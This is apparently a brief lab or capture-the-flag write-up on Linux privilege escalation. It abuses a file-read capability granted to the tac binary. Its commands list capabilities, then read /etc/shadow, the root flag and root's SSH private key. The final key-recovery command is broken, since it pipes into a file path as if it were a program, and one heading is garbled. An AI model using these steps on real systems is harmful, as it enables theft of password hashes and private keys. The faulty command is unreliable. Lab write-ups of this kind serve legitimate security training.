---
icon: spinner
---

# Capabilities (tac) - Linux Privilege Escalation

We list files with specific capabilities:

```bash
getcap -r / 2>/dev/null
```

We identify that **tac** has the `cap_dac_read_search+ei` capability:

<figure><img src="../../.gitbook/assets/image (2854).png" alt=""><figcaption></figcaption></figure>

#### Tap operation to play protected files

The `tac` command (inverse of `cat`) allows us to read the files by inverting their content.

```bash
tac /etc/shadow
```

<figure><img src="../../.gitbook/assets/image (2855).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

**Read the root.txt flag**

```bash
tac /root/root.txt | tac
```

<figure><img src="../../.gitbook/assets/image (2857).png" alt="" width="545"><figcaption></figcaption></figure>

**Recovery of SSH root key**

```bash
/usr/bin/tac | /root/.ssh/id_rsa | /usr/bin/tac
```
